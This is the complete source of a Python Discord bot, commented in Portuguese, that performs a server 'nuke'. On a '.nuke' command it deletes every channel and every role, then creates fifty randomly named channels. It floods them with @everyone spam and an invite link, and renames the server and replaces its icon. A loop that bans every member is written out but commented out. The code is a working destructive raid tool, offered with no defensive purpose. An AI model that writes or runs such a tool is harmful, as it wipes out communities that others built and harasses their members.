import discord, asyncio, random, string
import os
from discord.ext import commands
from dotenv import load_dotenv

load_dotenv()

TOKEN = os.getenv("TOKEN_DC")

intents = discord.Intents.all()
intents.members = True
intents.messages = True
bot = commands.Bot(command_prefix=".", intents=intents, help_command=None)

@bot.event
async def on_ready():
    print(f"{bot.user} on-line — diga .nuke em qualquer canal.")

# Comando que explode tudo
@bot.command(name="nuke")
async def nuke(ctx):
    guild = ctx.guild
    if not guild:
        return

    # 1) Apaga TODOS os canais
    for ch in guild.channels:
        try:
            await ch.delete()
        except:
            pass

    # 2) Apaga TODOS os cargos (exceto @everyone)
    for role in guild.roles[1:]:
        try:
            await role.delete()
        except:
            pass

    # 3) Bane TODOS os membros
    #for m in guild.members:
    #    try:
    #        await guild.ban(m, reason=".")
    #    except:
    #        pass

    # 4) Cria 50 canais com nomes aleatórios e spamma
    for i in range(50):
        try:
            ch = await guild.create_text_channel(''.join(random.choices(string.ascii_letters, k=10)))
            # Envia 5 mensagens em cada canal
            for _ in range(5):
                await ch.send("@everyone DARK URUMA NUKED YOU!!! https://discord.gg/3HFbV75DD8")
        except:
            pass

    # 5) Altera nome e ícone do servidor
    try:
        with open("icon.jpg", "rb") as img:
            await guild.edit(name="NUKED", icon=img.read())
    except:
        pass

    print("Servidor zerado.")
    await bot.close()

def acc():
    bot.run(TOKEN)

if __name__ == "__main__":
    acc()